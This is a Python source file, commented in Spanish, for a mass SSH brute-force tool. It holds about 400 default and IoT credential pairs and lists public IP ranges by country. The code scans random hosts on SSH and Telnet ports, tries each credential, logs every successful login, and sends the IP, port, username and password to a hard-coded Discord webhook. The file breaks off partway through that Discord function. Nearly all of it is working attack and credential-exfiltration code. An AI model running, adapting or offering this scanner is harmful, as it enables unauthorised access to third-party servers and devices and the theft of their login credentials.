#!/usr/bin/env python3
"""
SSH ULTRA BRUTE MINER v4.0
Mega combo con 400+ credenciales y minería ultrarrápida
"""

import socket
import time
import random
import threading
import paramiko
import sys
import json
import requests
from datetime import datetime
import os
import ipaddress
import concurrent.futures

# =============================================
# CONFIGURACIÓN AVANZADA
# =============================================
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1467370261618888984/DbciPM6YgUZsQBL7sUanfSKOd7pU-XOuKAA747SgoGmt78RdNlC_FncDjJU6sjo_-FjJ"
SCAN_DURATION = 600  # 10 minutos en segundos
MAX_THREADS = 800    # Aumentado para mayor velocidad
OUTPUT_FILE = "ssh_hits_mega.txt"
LOG_FILE = "miner_log_mega.json"
COMBO_FILE = "ssh_mega_combo.txt"

# =============================================
# MEGA COMBO DE 400+ CREDENCIALES SSH
# =============================================
SSH_CREDS = [
    # ============ TOP 100 - MÁS COMUNES ============
    ("root", ""),
    ("admin", ""),
    ("root", "root"),
    ("admin", "admin"),
    ("root", "123456"),
    ("admin", "123456"),
    ("root", "password"),
    ("admin", "password"),
    ("root", "12345678"),
    ("admin", "12345678"),
    ("root", "1234"),
    ("admin", "1234"),
    ("root", "12345"),
    ("admin", "12345"),
    ("root", "123456789"),
    ("admin", "123456789"),
    ("root", "1234567890"),
    ("admin", "1234567890"),
    ("root", "admin123"),
    ("admin", "admin123"),
    
    # ============ FÁBRICA/DEFAULT ============
    ("root", "default"),
    ("admin", "default"),
    ("root", "toor"),
    ("root", "admin"),
    ("admin", "root"),
    ("root", "pass"),
    ("admin", "pass"),
    ("root", "password1"),
    ("admin", "password1"),
    ("root", "Password"),
    ("admin", "Password"),
    ("root", "PASSWORD"),
    ("admin", "PASSWORD"),
    
    # ============ ISP/RUTERS ============
    ("admin", "admin1234"),
    ("admin", "1234"),
    ("root", "xc3511"),
    ("root", "vizxv"),
    ("root", "jvbzd"),
    ("root", "zte521"),
    ("root", "Zte521"),
    ("root", "Zte521@root"),
    ("root", "hi3518"),
    ("root", "jinhua1920"),
    ("root", "ikwb"),
    ("root", "dreambox"),
    ("root", "realtek"),
    ("root", "user"),
    ("root", "888888"),
    ("root", "666666"),
    ("root", "111111"),
    ("root", "555555"),
    ("root", "7777777"),
    ("root", "999999"),
    
    # ============ NÚMEROS SECUENCIALES ============
    ("root", "123"),
    ("admin", "123"),
    ("root", "321"),
    ("admin", "321"),
    ("root", "000000"),
    ("admin", "000000"),
    ("root", "11111111"),
    ("admin", "11111111"),
    ("root", "222222"),
    ("admin", "222222"),
    ("root", "333333"),
    ("admin", "333333"),
    ("root", "444444"),
    ("admin", "444444"),
    ("root", "555555"),
    ("admin", "555555"),
    ("root", "777777"),
    ("admin", "777777"),
    ("root", "88888888"),
    ("admin", "88888888"),
    ("root", "99999999"),
    ("admin", "99999999"),
    
    # ============ PATRONES SIMPLES ============
    ("root", "qwerty"),
    ("admin", "qwerty"),
    ("root", "abc123"),
    ("admin", "abc123"),
    ("root", "letmein"),
    ("admin", "letmein"),
    ("root", "monkey"),
    ("admin", "monkey"),
    ("root", "dragon"),
    ("admin", "dragon"),
    ("root", "baseball"),
    ("admin", "baseball"),
    ("root", "football"),
    ("admin", "football"),
    ("root", "master"),
    ("admin", "master"),
    ("root", "hello"),
    ("admin", "hello"),
    ("root", "freedom"),
    ("admin", "freedom"),
    ("root", "whatever"),
    ("admin", "whatever"),
    
    # ============ AÑOS ============
    ("root", "2000"),
    ("admin", "2000"),
    ("root", "2001"),
    ("admin", "2001"),
    ("root", "2010"),
    ("admin", "2010"),
    ("root", "2011"),
    ("admin", "2011"),
    ("root", "2012"),
    ("admin", "2012"),
    ("root", "2013"),
    ("admin", "2013"),
    ("root", "2014"),
    ("admin", "2014"),
    ("root", "2015"),
    ("admin", "2015"),
    ("root", "2016"),
    ("admin", "2016"),
    ("root", "2017"),
    ("admin", "2017"),
    ("root", "2018"),
    ("admin", "2018"),
    ("root", "2019"),
    ("admin", "2019"),
    ("root", "2020"),
    ("admin", "2020"),
    ("root", "2021"),
    ("admin", "2021"),
    ("root", "2022"),
    ("admin", "2022"),
    ("root", "2023"),
    ("admin", "2023"),
    ("root", "2024"),
    ("admin", "2024"),
    
    # ============ TELEFONOS ============
    ("root", "123123"),
    ("admin", "123123"),
    ("root", "111222"),
    ("admin", "111222"),
    ("root", "112233"),
    ("admin", "112233"),
    ("root", "121212"),
    ("admin", "121212"),
    ("root", "123321"),
    ("admin", "123321"),
    ("root", "1234567"),
    ("admin", "1234567"),
    ("root", "7654321"),
    ("admin", "7654321"),
    
    # ============ DISPOSITIVOS IoT ============
    ("pi", "raspberry"),
    ("raspberrypi", "raspberry"),
    ("ubnt", "ubnt"),
    ("ubnt", "bngu61"),
    ("ubnt", "bngu62"),
    ("ubnt", "bngu63"),
    ("support", "support"),
    ("user", "user"),
    ("guest", "guest"),
    ("test", "test"),
    ("ftp", "ftp"),
    ("anonymous", ""),
    ("oracle", "oracle"),
    ("postgres", "postgres"),
    ("mysql", "mysql"),
    ("nagios", "nagios"),
    ("nagiosadmin", "nagios"),
    ("cacti", "cacti"),
    ("cactiuser", "cacti"),
    
    # ============ MARCAS ESPECÍFICAS ============
    ("admin", "password123"),
    ("admin", "admin123456"),
    ("admin", "superuser"),
    ("admin", "supervisor"),
    ("administrator", ""),
    ("administrator", "admin"),
    ("administrator", "password"),
    ("Administrator", "admin"),
    ("service", "service"),
    ("operator", "operator"),
    ("backup", "backup"),
    ("tech", "tech"),
    ("demo", "demo"),
    ("cisco", "cisco"),
    ("cisco", "ciscopix"),
    ("hpsupport", "hpsupport"),
    ("hp", "hp"),
    ("dell", "dell"),
    ("lenovo", "lenovo"),
    ("asus", "asus"),
    ("toshiba", "toshiba"),
    ("samsung", "samsung"),
    ("linksys", "linksys"),
    ("netgear", "netgear"),
    ("dlink", "dlink"),
    ("d-link", "d-link"),
    ("tplink", "tplink"),
    ("tp-link", "tp-link"),
    
    # ============ LINUX/UNIX ============
    ("ubuntu", "ubuntu"),
    ("debian", "debian"),
    ("centos", "centos"),
    ("fedora", "fedora"),
    ("opensuse", "opensuse"),
    ("arch", "arch"),
    ("gentoo", "gentoo"),
    ("alpine", "alpine"),
    ("vagrant", "vagrant"),
    ("docker", "docker"),
    ("kali", "kali"),
    ("backbox", "backbox"),
    ("parrot", "parrot"),
    ("mint", "mint"),
    ("oracle", "oracle"),
    ("redhat", "redhat"),
    
    # ============ EMPRESAS ============
    ("oracle", "oracle123"),
    ("oracle", "oracle12c"),
    ("sql", "sql"),
    ("sa", ""),
    ("sa", "sa"),
    ("sa", "sql"),
    ("sys", "sys"),
    ("system", "system"),
    ("system", "manager"),
    ("sysadmin", "sysadmin"),
    ("dbadmin", "dbadmin"),
    ("webadmin", "webadmin"),
    ("web", "web"),
    ("www", "www"),
    ("www-data", "www-data"),
    ("apache", "apache"),
    ("nginx", "nginx"),
    ("tomcat", "tomcat"),
    ("jboss", "jboss"),
    ("weblogic", "weblogic"),
    ("websphere", "websphere"),
    
    # ============ REDES ============
    ("network", "network"),
    ("netadmin", "netadmin"),
    ("router", "router"),
    ("switch", "switch"),
    ("firewall", "firewall"),
    ("fwadmin", "fwadmin"),
    ("security", "security"),
    ("secadmin", "secadmin"),
    ("backup", "backup123"),
    ("backup", "backupadmin"),
    
    # ============ CONTRASEÑAS FUERTES COMUNES ============
    ("root", "P@ssw0rd"),
    ("admin", "P@ssw0rd"),
    ("root", "P@ssword"),
    ("admin", "P@ssword"),
    ("root", "P@ssword123"),
    ("admin", "P@ssword123"),
    ("root", "Passw0rd!"),
    ("admin", "Passw0rd!"),
    ("root", "Admin123!"),
    ("admin", "Admin123!"),
    ("root", "Admin@123"),
    ("admin", "Admin@123"),
    ("root", "Admin#123"),
    ("admin", "Admin#123"),
    ("root", "!QAZ2wsx"),
    ("admin", "!QAZ2wsx"),
    ("root", "1qaz2wsx"),
    ("admin", "1qaz2wsx"),
    ("root", "1q2w3e4r"),
    ("admin", "1q2w3e4r"),
    ("root", "1q2w3e4r5t"),
    ("admin", "1q2w3e4r5t"),
    ("root", "q1w2e3r4"),
    ("admin", "q1w2e3r4"),
    ("root", "q1w2e3r4t5"),
    ("admin", "q1w2e3r4t5"),
    
    # ============ ESPECIALES ============
    ("root", "!@#$%"),
    ("admin", "!@#$%"),
    ("root", "!@#$%^"),
    ("admin", "!@#$%^"),
    ("root", "!@#$%^&"),
    ("admin", "!@#$%^&"),
    ("root", "!@#$%^&*"),
    ("admin", "!@#$%^&*"),
    ("root", "!@#$%^&*()"),
    ("admin", "!@#$%^&*()"),
    
    # ============ PALABRAS COMUNES ============
    ("root", "welcome"),
    ("admin", "welcome"),
    ("root", "login"),
    ("admin", "login"),
    ("root", "pass123"),
    ("admin", "pass123"),
    ("root", "secret"),
    ("admin", "secret"),
    ("root", "private"),
    ("admin", "private"),
    ("root", "access"),
    ("admin", "access"),
    ("root", "server"),
    ("admin", "server"),
    ("root", "client"),
    ("admin", "client"),
    ("root", "host"),
    ("admin", "host"),
    ("root", "local"),
    ("admin", "local"),
    ("root", "remote"),
    ("admin", "remote"),
    
    # ============ COMBINACIONES ============
    ("root", "root123"),
    ("admin", "admin123"),
    ("root", "rootroot"),
    ("admin", "adminadmin"),
    ("root", "rootadmin"),
    ("admin", "adminroot"),
    ("root", "rootpass"),
    ("admin", "adminpass"),
    ("root", "rootpassword"),
    ("admin", "adminpassword"),
    ("root", "roottoor"),
    ("admin", "admintoor"),
    
    # ============ MÁS ISP/RUTERS ESPECÍFICOS ============
    ("root", "7ujMko0admin"),
    ("root", "7ujMko0vizxv"),
    ("root", "7ujMko0admin"),
    ("root", "xc3511xc3511"),
    ("root", "jinhua1234"),
    ("root", "zxin10"),
    ("root", "zxin20"),
    ("root", "zxin30"),
    ("root", "hikvision"),
    ("root", "hik12345"),
    ("admin", "1111"),
    ("admin", "1234"),
    ("admin", "4321"),
    ("admin", "12345"),
    ("admin", "54321"),
    ("admin", "1234567"),
    ("admin", "7654321"),
    ("admin", "12345678"),
    ("admin", "87654321"),
    ("admin", "123456789"),
    ("admin", "987654321"),
    
    # ============ MÁS DISPOSITIVOS ============
    ("root", "anko"),
    ("root", "defaultpw"),
    ("root", "juantech"),
    ("root", "jvbzd"),
    ("root", "klv123"),
    ("root", "klv1234"),
    ("root", "meinsm"),
    ("root", "mtlk"),
    ("root", "nsk"),
    ("root", "privileged"),
    ("root", "realtek"),
    ("root", "supervisor"),
    ("root", "support"),
    ("root", "system"),
    ("root", "tech"),
    ("root", "user"),
    ("root", "vizxv"),
    ("root", "xc3511"),
    ("root", "xmhdipc"),
    ("root", "zlxx."),
    
    # ============ ÚLTIMAS 100 ============
    ("root", "0"),
    ("admin", "0"),
    ("root", "00"),
    ("admin", "00"),
    ("root", "000"),
    ("admin", "000"),
    ("root", "0000"),
    ("admin", "0000"),
    ("root", "00000"),
    ("admin", "00000"),
    ("root", "000000"),
    ("admin", "000000"),
    ("root", "0000000"),
    ("admin", "0000000"),
    ("root", "00000000"),
    ("admin", "00000000"),
    ("root", "1111"),
    ("admin", "1111"),
    ("root", "11111"),
    ("admin", "11111"),
    ("root", "111111"),
    ("admin", "111111"),
    ("root", "1111111"),
    ("admin", "1111111"),
    ("root", "11111111"),
    ("admin", "11111111"),
    ("root", "2222"),
    ("admin", "2222"),
    ("root", "22222"),
    ("admin", "22222"),
    ("root", "222222"),
    ("admin", "222222"),
    ("root", "2222222"),
    ("admin", "2222222"),
    ("root", "22222222"),
    ("admin", "22222222"),
    ("root", "3333"),
    ("admin", "3333"),
    ("root", "33333"),
    ("admin", "33333"),
    ("root", "333333"),
    ("admin", "333333"),
    ("root", "3333333"),
    ("admin", "3333333"),
    ("root", "33333333"),
    ("admin", "33333333"),
    ("root", "4444"),
    ("admin", "4444"),
    ("root", "44444"),
    ("admin", "44444"),
    ("root", "444444"),
    ("admin", "444444"),
    ("root", "4444444"),
    ("admin", "4444444"),
    ("root", "44444444"),
    ("admin", "44444444"),
    ("root", "5555"),
    ("admin", "5555"),
    ("root", "55555"),
    ("admin", "55555"),
    ("root", "555555"),
    ("admin", "555555"),
    ("root", "5555555"),
    ("admin", "5555555"),
    ("root", "55555555"),
    ("admin", "55555555"),
    ("root", "6666"),
    ("admin", "6666"),
    ("root", "66666"),
    ("admin", "66666"),
    ("root", "666666"),
    ("admin", "666666"),
    ("root", "6666666"),
    ("admin", "6666666"),
    ("root", "66666666"),
    ("admin", "66666666"),
    ("root", "7777"),
    ("admin", "7777"),
    ("root", "77777"),
    ("admin", "77777"),
    ("root", "777777"),
    ("admin", "777777"),
    ("root", "7777777"),
    ("admin", "7777777"),
    ("root", "77777777"),
    ("admin", "77777777"),
    ("root", "8888"),
    ("admin", "8888"),
    ("root", "88888"),
    ("admin", "88888"),
    ("root", "888888"),
    ("admin", "888888"),
    ("root", "8888888"),
    ("admin", "8888888"),
    ("root", "88888888"),
    ("admin", "88888888"),
    ("root", "9999"),
    ("admin", "9999"),
    ("root", "99999"),
    ("admin", "99999"),
    ("root", "999999"),
    ("admin", "999999"),
    ("root", "9999999"),
    ("admin", "9999999"),
    ("root", "99999999"),
    ("admin", "99999999"),
]

# Verificar que tenemos 400+ credenciales
print(f"[+] Total credenciales cargadas: {len(SSH_CREDS)}")

# =============================================
# RANGOS IP ACTIVOS MASIVOS
# =============================================
HOT_RANGES = [
    # Redes privadas (60%)
    ("192.168.0.0", "192.168.255.255"),
    ("10.0.0.0", "10.255.255.255"),
    ("172.16.0.0", "172.31.255.255"),
    
    # Brasil (15%)
    ("177.0.0.0", "177.127.255.255"),
    ("179.0.0.0", "179.127.255.255"),
    ("187.0.0.0", "187.127.255.255"),
    ("189.0.0.0", "189.127.255.255"),
    ("200.0.0.0", "200.127.255.255"),
    ("201.0.0.0", "201.127.255.255"),
    
    # México (5%)
    ("187.188.0.0", "187.191.255.255"),
    ("189.144.0.0", "189.159.255.255"),
    ("200.1.0.0", "200.15.255.255"),
    ("201.103.0.0", "201.111.255.255"),
    
    # Colombia (5%)
    ("186.0.0.0", "186.63.255.255"),
    ("190.0.0.0", "190.63.255.255"),
    ("200.12.0.0", "200.15.255.255"),
    
    # Argentina (5%)
    ("179.32.0.0", "179.47.255.255"),
    ("181.0.0.0", "181.63.255.255"),
    ("186.0.0.0", "186.31.255.255"),
    ("190.0.0.0", "190.31.255.255"),
    ("200.3.0.0", "200.7.255.255"),
    
    # Chile (5%)
    ("152.172.0.0", "152.175.255.255"),
    ("179.0.0.0", "179.7.255.255"),
    ("186.0.0.0", "186.15.255.255"),
    ("190.0.0.0", "190.15.255.255"),
    ("200.1.0.0", "200.3.255.255"),
    
    # Perú (5%)
    ("179.48.0.0", "179.63.255.255"),
    ("181.64.0.0", "181.95.255.255"),
    ("186.0.0.0", "186.31.255.255"),
    ("190.64.0.0", "190.95.255.255"),
    ("200.60.0.0", "200.63.255.255"),
    
    # Venezuela (5%)
    ("179.64.0.0", "179.79.255.255"),
    ("181.224.0.0", "181.239.255.255"),
    ("186.88.0.0", "186.95.255.255"),
    ("190.160.0.0", "190.175.255.255"),
    
    # España (10%)
    ("37.0.0.0", "37.127.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("62.0.0.0", "62.63.255.255"),
    ("78.0.0.0", "78.63.255.255"),
    ("79.0.0.0", "79.63.255.255"),
    ("80.0.0.0", "80.63.255.255"),
    ("81.0.0.0", "81.63.255.255"),
    ("82.0.0.0", "82.63.255.255"),
    ("83.0.0.0", "83.63.255.255"),
    ("84.0.0.0", "84.63.255.255"),
    ("85.0.0.0", "85.63.255.255"),
    ("86.0.0.0", "86.63.255.255"),
    ("87.0.0.0", "87.63.255.255"),
    ("88.0.0.0", "88.63.255.255"),
    ("89.0.0.0", "89.63.255.255"),
    ("90.0.0.0", "90.63.255.255"),
    ("91.0.0.0", "91.63.255.255"),
    ("92.0.0.0", "92.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
    ("94.0.0.0", "94.63.255.255"),
    ("95.0.0.0", "95.63.255.255"),
    
    # USA (15%)
    ("24.0.0.0", "24.63.255.255"),
    ("50.0.0.0", "50.63.255.255"),
    ("66.0.0.0", "66.63.255.255"),
    ("67.0.0.0", "67.63.255.255"),
    ("68.0.0.0", "68.63.255.255"),
    ("69.0.0.0", "69.63.255.255"),
    ("70.0.0.0", "70.63.255.255"),
    ("71.0.0.0", "71.63.255.255"),
    ("72.0.0.0", "72.63.255.255"),
    ("73.0.0.0", "73.63.255.255"),
    ("74.0.0.0", "74.63.255.255"),
    ("75.0.0.0", "75.63.255.255"),
    ("76.0.0.0", "76.63.255.255"),
    ("98.0.0.0", "98.63.255.255"),
    ("99.0.0.0", "99.63.255.255"),
    
    # Alemania (10%)
    ("31.0.0.0", "31.63.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("62.0.0.0", "62.63.255.255"),
    ("77.0.0.0", "77.63.255.255"),
    ("78.0.0.0", "78.63.255.255"),
    ("79.0.0.0", "79.63.255.255"),
    ("80.0.0.0", "80.63.255.255"),
    ("81.0.0.0", "81.63.255.255"),
    ("82.0.0.0", "82.63.255.255"),
    ("83.0.0.0", "83.63.255.255"),
    ("84.0.0.0", "84.63.255.255"),
    ("85.0.0.0", "85.63.255.255"),
    ("87.0.0.0", "87.63.255.255"),
    ("88.0.0.0", "88.63.255.255"),
    ("89.0.0.0", "89.63.255.255"),
    ("91.0.0.0", "91.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
    ("94.0.0.0", "94.63.255.255"),
    ("95.0.0.0", "95.63.255.255"),
    
    # Francia (10%)
    ("37.0.0.0", "37.63.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("62.0.0.0", "62.63.255.255"),
    ("78.0.0.0", "78.63.255.255"),
    ("79.0.0.0", "79.63.255.255"),
    ("80.0.0.0", "80.63.255.255"),
    ("81.0.0.0", "81.63.255.255"),
    ("82.0.0.0", "82.63.255.255"),
    ("83.0.0.0", "83.63.255.255"),
    ("84.0.0.0", "84.63.255.255"),
    ("85.0.0.0", "85.63.255.255"),
    ("86.0.0.0", "86.63.255.255"),
    ("87.0.0.0", "87.63.255.255"),
    ("88.0.0.0", "88.63.255.255"),
    ("89.0.0.0", "89.63.255.255"),
    ("90.0.0.0", "90.63.255.255"),
    ("91.0.0.0", "91.63.255.255"),
    ("92.0.0.0", "92.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
    ("94.0.0.0", "94.63.255.255"),
    ("95.0.0.0", "95.63.255.255"),
    
    # Italia (10%)
    ("37.0.0.0", "37.63.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("62.0.0.0", "62.63.255.255"),
    ("78.0.0.0", "78.63.255.255"),
    ("79.0.0.0", "79.63.255.255"),
    ("80.0.0.0", "80.63.255.255"),
    ("81.0.0.0", "81.63.255.255"),
    ("82.0.0.0", "82.63.255.255"),
    ("83.0.0.0", "83.63.255.255"),
    ("84.0.0.0", "84.63.255.255"),
    ("85.0.0.0", "85.63.255.255"),
    ("86.0.0.0", "86.63.255.255"),
    ("87.0.0.0", "87.63.255.255"),
    ("88.0.0.0", "88.63.255.255"),
    ("89.0.0.0", "89.63.255.255"),
    ("90.0.0.0", "90.63.255.255"),
    ("91.0.0.0", "91.63.255.255"),
    ("92.0.0.0", "92.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
    ("94.0.0.0", "94.63.255.255"),
    ("95.0.0.0", "95.63.255.255"),
    
    # Reino Unido (10%)
    ("31.0.0.0", "31.63.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("62.0.0.0", "62.63.255.255"),
    ("77.0.0.0", "77.63.255.255"),
    ("78.0.0.0", "78.63.255.255"),
    ("79.0.0.0", "79.63.255.255"),
    ("80.0.0.0", "80.63.255.255"),
    ("81.0.0.0", "81.63.255.255"),
    ("82.0.0.0", "82.63.255.255"),
    ("83.0.0.0", "83.63.255.255"),
    ("84.0.0.0", "84.63.255.255"),
    ("85.0.0.0", "85.63.255.255"),
    ("86.0.0.0", "86.63.255.255"),
    ("87.0.0.0", "87.63.255.255"),
    ("88.0.0.0", "88.63.255.255"),
    ("89.0.0.0", "89.63.255.255"),
    ("90.0.0.0", "90.63.255.255"),
    ("91.0.0.0", "91.63.255.255"),
    ("92.0.0.0", "92.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
    ("94.0.0.0", "94.63.255.255"),
    ("95.0.0.0", "95.63.255.255"),
    
    # Rusia (10%)
    ("31.0.0.0", "31.63.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("62.0.0.0", "62.63.255.255"),
    ("77.0.0.0", "77.63.255.255"),
    ("78.0.0.0", "78.63.255.255"),
    ("79.0.0.0", "79.63.255.255"),
    ("80.0.0.0", "80.63.255.255"),
    ("81.0.0.0", "81.63.255.255"),
    ("82.0.0.0", "82.63.255.255"),
    ("83.0.0.0", "83.63.255.255"),
    ("84.0.0.0", "84.63.255.255"),
    ("85.0.0.0", "85.63.255.255"),
    ("86.0.0.0", "86.63.255.255"),
    ("87.0.0.0", "87.63.255.255"),
    ("88.0.0.0", "88.63.255.255"),
    ("89.0.0.0", "89.63.255.255"),
    ("90.0.0.0", "90.63.255.255"),
    ("91.0.0.0", "91.63.255.255"),
    ("92.0.0.0", "92.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
    ("94.0.0.0", "94.63.255.255"),
    ("95.0.0.0", "95.63.255.255"),
    
    # China (10%)
    ("36.0.0.0", "36.63.255.255"),
    ("42.0.0.0", "42.63.255.255"),
    ("49.0.0.0", "49.63.255.255"),
    ("58.0.0.0", "58.63.255.255"),
    ("59.0.0.0", "59.63.255.255"),
    ("60.0.0.0", "60.63.255.255"),
    ("61.0.0.0", "61.63.255.255"),
    ("112.0.0.0", "112.63.255.255"),
    ("113.0.0.0", "113.63.255.255"),
    ("114.0.0.0", "114.63.255.255"),
    ("115.0.0.0", "115.63.255.255"),
    ("116.0.0.0", "116.63.255.255"),
    ("117.0.0.0", "117.63.255.255"),
    ("118.0.0.0", "118.63.255.255"),
    ("119.0.0.0", "119.63.255.255"),
    ("120.0.0.0", "120.63.255.255"),
    ("121.0.0.0", "121.63.255.255"),
    ("122.0.0.0", "122.63.255.255"),
    ("123.0.0.0", "123.63.255.255"),
    ("124.0.0.0", "124.63.255.255"),
    ("125.0.0.0", "125.63.255.255"),
    ("126.0.0.0", "126.63.255.255"),
    ("183.0.0.0", "183.63.255.255"),
    ("202.0.0.0", "202.63.255.255"),
    ("203.0.0.0", "203.63.255.255"),
    ("210.0.0.0", "210.63.255.255"),
    ("211.0.0.0", "211.63.255.255"),
    ("218.0.0.0", "218.63.255.255"),
    ("219.0.0.0", "219.63.255.255"),
    ("220.0.0.0", "220.63.255.255"),
    ("221.0.0.0", "221.63.255.255"),
    ("222.0.0.0", "222.63.255.255"),
    ("223.0.0.0", "223.63.255.255"),
]

# =============================================
# PUERTOS SSH MÁS COMUNES (AUMENTADO)
# =============================================
SSH_PORTS = [
    22,      # Standard SSH
    2222,    # Alternate SSH
    22222,   # Common alternate
    22223,
    22224,
    22225,
    22226,
    22227,
    22228,
    22229,
    2200,
    2201,
    2202,
    2203,
    2204,
    2205,
    2206,
    2207,
    2208,
    2209,
    2210,
    2211,
    2212,
    2213,
    2214,
    2215,
    2216,
    2217,
    2218,
    2219,
    2220,
    2221,
    23,      # Telnet (a veces SSH)
    2323,    # Alternate Telnet
    2000,
    2001,
    2002,
    2003,
    2004,
    2005,
    2006,
    2007,
    2008,
    2009,
    2010,
    2011,
    2012,
    2013,
    2014,
    2015,
    2016,
    2017,
    2018,
    2019,
    2020,
    2021,
    2022,
    2023,
    2024,
    2025,
    2026,
    2027,
    2028,
    2029,
    2030,
    2031,
    2032,
    2033,
    2034,
    2035,
    2036,
    2037,
    2038,
    2039,
    2040,
]

# =============================================
# CLASE SSH MEGA MINER
# =============================================
class SSHMegaMiner:
    def __init__(self):
        self.running = True
        self.start_time = time.time()
        self.hits = []
        self.stats = {
            'scanned': 0,
            'open_ports': 0,
            'hits': 0,
            'failed': 0,
            'ips_generated': 0,
            'speed': 0,
            'credentials_tested': 0
        }
        self.lock = threading.Lock()
        self.port_cache = {}
        
        # Inicializar archivos
        self.init_files()
        
        print(f"[⚡] SSH MEGA MINER iniciado - {len(SSH_CREDS)} credenciales")
    
    def init_files(self):
        """Inicializar archivos de salida"""
        # Guardar combo completo
        with open(COMBO_FILE, 'w') as f:
            f.write(f"# SSH MEGA COMBO - {len(SSH_CREDS)} credenciales\n")
            f.write(f"# Generado: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
            for i, (user, passw) in enumerate(SSH_CREDS, 1):
                f.write(f"{user}:{passw}\n")
        
        # Archivo de hits
        with open(OUTPUT_FILE, 'w') as f:
            f.write(f"# SSH MEGA HITS - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("# Formato: IP:PORT:USER:PASSWORD\n\n")
        
        # Archivo JSON para logs
        with open(LOG_FILE, 'w') as f:
            json.dump({
                'start_time': datetime.now().isoformat(),
                'duration': SCAN_DURATION,
                'total_credentials': len(SSH_CREDS),
                'hits': []
            }, f, indent=2)
    
    def generate_random_ip(self):
        """Generar IP aleatoria optimizada"""
        start_range, end_range = random.choice(HOT_RANGES)
        start = list(map(int, start_range.split('.')))
        end = list(map(int, end_range.split('.')))
        
        # Generar IP aleatoria dentro del rango
        return ".".join(str(random.randint(start[i], end[i])) for i in range(4))
    
    def check_port_fast(self, ip, port, timeout=0.15):
        """Verificación ultra rápida de puerto con caché"""
        cache_key = f"{ip}:{port}"
        
        if cache_key in self.port_cache:
            if time.time() - self.port_cache[cache_key]['time'] < 300:  # 5 minutos cache
                return self.port_cache[cache_key]['open']
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        try:
            result = sock.connect_ex((ip, port))
            is_open = result == 0
            sock.close()
            
            # Guardar en caché
            self.port_cache[cache_key] = {
                'open': is_open,
                'time': time.time()
            }
            
            return is_open
        except:
            sock.close()
            return False
    
    def try_ssh_login_ultrafast(self, ip, port, username, password, timeout=0.8):
        """Intento de login SSH ultra rápido con detección inteligente"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Configuración para velocidad extrema
            ssh.connect(
                ip, port,
                username=username or '',
                password=password or '',
                timeout=timeout,
                look_for_keys=False,
                allow_agent=False,
                banner_timeout=timeout,
                auth_timeout=timeout
            )
            
            # Verificación mínima
            stdin, stdout, stderr = ssh.exec_command("echo OK", timeout=0.3)
            output = stdout.read().decode().strip()
            
            ssh.close()
            
            with self.lock:
                self.stats['credentials_tested'] += 1
            
            return True
            
        except paramiko.AuthenticationException:
            with self.lock:
                self.stats['credentials_tested'] += 1
            return False
        except Exception as e:
            return False
    
    def process_ip_ultrafast(self, ip):
        """Procesamiento ultra rápido de IP"""
        if not self.running:
            return
        
        # Probar puertos SSH con timeout mínimo
        for port in SSH_PORTS[:20]:  # Solo primeros 20 puertos para velocidad
            if not self.running:
                return
            
            # Verificación de puerto ultra rápida
            if self.check_port_fast(ip, port, timeout=0.1):
                with self.lock:
                    self.stats['open_ports'] += 1
                
                # Seleccionar credenciales más probables primero
                # Orden: vacías -> comunes -> específicas
                cred_groups = [
                    SSH_CREDS[:20],    # Top 20 más comunes
                    SSH_CREDS[20:50],   # Siguientes 30
                    SSH_CREDS[50:100],  # Primeras 100
                    SSH_CREDS[100:200], # Siguientes 100
                    SSH_CREDS[200:]     # Resto
                ]
                
                for cred_group in cred_groups:
                    if not self.running:
                        return
                    
                    for username, password in cred_group:
                        if not self.running:
                            return
                        
                        if self.try_ssh_login_ultrafast(ip, port, username, password, timeout=0.5):
                            # ¡HIT ENCONTRADO!
                            hit_data = {
                                'ip': ip,
                                'port': port,
                                'username': username or 'none',
                                'password': password or 'empty',
                                'timestamp': datetime.now().isoformat(),
                                'protocol': 'SSH',
                                'method': 'ULTRAFAST'
                            }
                            
                            with self.lock:
                                self.stats['hits'] += 1
                                self.hits.append(hit_data)
                            
                            # Guardar hit
                            self.save_hit(hit_data)
                            
                            # Enviar a Discord
                            self.send_to_discord(hit_data)
                            
                            print(f"[🎯] HIT: {ip}:{port} - {username}:{password}")
                            return  # Salir después de encontrar una credencial
        
        with self.lock:
            self.stats['scanned'] += 1
    
    def save_hit(self, hit_data):
        """Guardar hit en archivos"""
        txt_line = f"{hit_data['ip']}:{hit_data['port']}:{hit_data['username']}:{hit_data['password']}\n"
        
        with self.lock:
            # Archivo TXT
            with open(OUTPUT_FILE, 'a') as f:
                f.write(txt_line)
            
            # Archivo de hits detallado
            with open("detailed_hits.txt", 'a') as f:
                f.write(f"{datetime.now().strftime('%Y-%m-%d %H:%M:%S')} - {txt_line}")
            
            # Actualizar JSON
            try:
                with open(LOG_FILE, 'r') as f:
                    data = json.load(f)
            except:
                data = {'hits': []}
            
            data['hits'].append(hit_data)
            
            with open(LOG_FILE, 'w') as f:
                json.dump(data, f, indent=2)
    
    def send_to_discord(self, hit_data):
        """Enviar hit a Discord"""
        if not DISCORD_WEBHOOK_URL or "YOUR_WEBHOOK" in DISCORD_WEBHOOK_URL:
            return
        
        embed = {
            "title": "🚨 SSH HIT ENCONTRADO (MEGA COMBO)",
            "color": 0x00ff00,
            "fields": [
                {"name": "IP", "value": f"`{hit_data['ip']}`", "inline": True},
                {"name": "Puerto", "value": f"`{hit_data['port']}`", "inline": True},
                {"name": "Usuario", "value": f"`{hit_data['username']}`", "inline": True},
                {"name": "Contraseña", "value": f"`{hit_data['password']}`", "inline": True},
                {"name": "Método", "value": hit_data['method'], "inline": True},
